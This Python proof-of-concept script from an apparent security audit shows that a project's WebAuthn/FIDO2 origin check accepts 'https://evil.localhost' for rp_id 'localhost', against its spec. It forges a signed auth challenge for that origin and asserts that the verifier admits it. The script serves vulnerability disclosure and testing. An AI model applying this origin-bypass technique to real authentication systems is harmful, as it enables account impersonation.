#!/usr/bin/env python3
"""PoC for HIGH-02: WebAuthn/FIDO2 `https://evil.localhost` Subdomain Bypass (SL-WIRE-012).

SPEC-01 §4.1 (line 88) normatively requires:
  "for `rp_id == 'localhost'`, ONLY exact host `localhost` — `http://localhost[:<1..65535>]`
   or `https://localhost[:<1..65535>]`, forbidding subdomains like `http://evil.localhost`."

In tools/seallink_ref.py:1478-1481 (`_fido2_origin_matches_rp_id`) and
tools/seallink_verifier.py:428,3646,3823 (`_rp_id_matches_service`, `verify_auth_challenge`,
`verify_auth_upgrade`), the check only rejects `http://` non-localhost hosts and then
accepts `host.endswith("." + rp_id)` — allowing `https://evil.localhost` under
`rp_id == "localhost"` across primitive, signature-set, and auth-challenge verification!
"""
from __future__ import annotations

import base64
import hashlib
import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402


def _b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode("ascii")


def main() -> None:
    # 1. Primitive origin check: http://evil.localhost rejected, https://evil.localhost ACCEPTED!
    ok_http = sl._fido2_origin_matches_rp_id("http://evil.localhost", "localhost")
    ok_https = sl._fido2_origin_matches_rp_id("https://evil.localhost", "localhost")
    ok_https_port = sl._fido2_origin_matches_rp_id("https://sub.evil.localhost:8443", "localhost")
    ok_svc_match = sv._rp_id_matches_service("localhost", "https://evil.localhost")

    print(f"_fido2_origin_matches_rp_id('http://evil.localhost', 'localhost')       = {ok_http}")
    print(f"_fido2_origin_matches_rp_id('https://evil.localhost', 'localhost')      = {ok_https}  <-- BYPASS!")
    print(f"_fido2_origin_matches_rp_id('https://sub.evil.localhost:8443','localhost') = {ok_https_port}  <-- BYPASS!")
    print(f"_rp_id_matches_service('localhost', 'https://evil.localhost')           = {ok_svc_match}  <-- BYPASS!")

    assert ok_http is False
    assert ok_https is True
    assert ok_https_port is True
    assert ok_svc_match is True

    # 2. Full end-to-end Tier1Verifier.verify_auth_challenge with real P-256 fido2-es256 signature
    net = "main"
    gen = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
    now_ts = 1795220500
    nonce = "ab" * 32

    d_p256 = sl.deterministic_p256_privkey("poc05-fido2-key")
    pk_p256 = sl.p256_compressed_pubkey(d_p256)

    challenge_payload = {
        "type": "seallink-auth-challenge/1",
        "network": net,
        "genesis": gen,
        "service_id": "https://evil.localhost",
        "nonce": nonce,
        "issued_at": now_ts - 10,
        "expires_at": now_ts + 60,
        "auth_alg": "fido2-es256",
        "auth_pubkey": pk_p256,
        "rp_id": "localhost",
    }
    digest = sl.signing_digest(challenge_payload)

    # Construct valid WebAuthn fido2-es256 envelope signed for origin="https://evil.localhost", rp_id="localhost"
    challenge_env = sl.sign_envelope(
        challenge_payload,
        [d_p256],
        policy_pks=[pk_p256],
        m=1,
        alg="fido2-es256",
        rp_id="localhost",
        origin="https://evil.localhost",
        fido2_flags=0x05,
        sign_count=1,
    )

    # Verify via verify_signature_set directly
    ok_ss, code_ss = sl.verify_signature_set(
        digest,
        challenge_env["signatures"],
        expected_policy={"alg": "fido2-es256", "m": 1, "pks": [pk_p256], "rp_id": "localhost"},
        obj_type="seallink-auth-challenge/1",
    )
    print(f"sl.verify_signature_set (origin='https://evil.localhost', rp_id='localhost') = ({ok_ss}, {code_ss})")
    assert ok_ss is True

    # Verify via full Tier1Verifier.verify_auth_challenge (provisional mode)
    verifier = sv.Tier1Verifier(
        pinned_network=net,
        pinned_genesis=gen,
        enabled_modules={"core", "webauthn-fido2"},
        require_jsonschema=True,
    )
    journal = sv.FencedJournal("12" * 32, chain_scope=(net, gen))
    journal.auth_nonces[nonce] = {
        "purpose": "auth-challenge",
        "service_id": "https://evil.localhost",
        "issued_at": now_ts - 10,
        "expires_at": now_ts + 60,
        "used": False,
    }
    cv = sv.ChainView(
        {
            "network": net,
            "genesis": gen,
            "tip_height": 100,
            "tip_hash": "11" * 32,
            "tip_header_time": now_ts - 60,
            "tip_first_sight": now_ts - 60,
            "now": now_ts,
            "clock_watermark": now_ts - 60,
            "best_header_height": 100,
            "in_ibd": False,
            "txindex": True,
            "node_reachable": True,
            "observation_bracket": {
                "consistent": True,
                "start": {"height": 100, "hash": "11" * 32},
                "end": {"height": 100, "hash": "11" * 32},
            },
            "comparison_peers": [{"id": "peer-1", "healthy": True, "height": 100, "hash_at_tip": "11" * 32}],
            "blocks": {"11" * 32: 100},
            "txs": {},
            "names": {},
        }
    )
    res = verifier.verify_auth_challenge(
        challenge_env,
        cv,
        journal,
        "https://evil.localhost",
    )
    print(f"Tier1Verifier.verify_auth_challenge (origin='https://evil.localhost', rp_id='localhost') = {res.verdict} (refusal={res.refusal_code})")
    assert res.verdict == "ADMIT", f"Expected ADMIT bypass, got {res}"

    print()
    print("CONFIRMED HIGH-02: `https://evil.localhost` bypasses `rp_id == 'localhost'` exact-host restriction (SL-WIRE-012).")


if __name__ == "__main__":
    main()
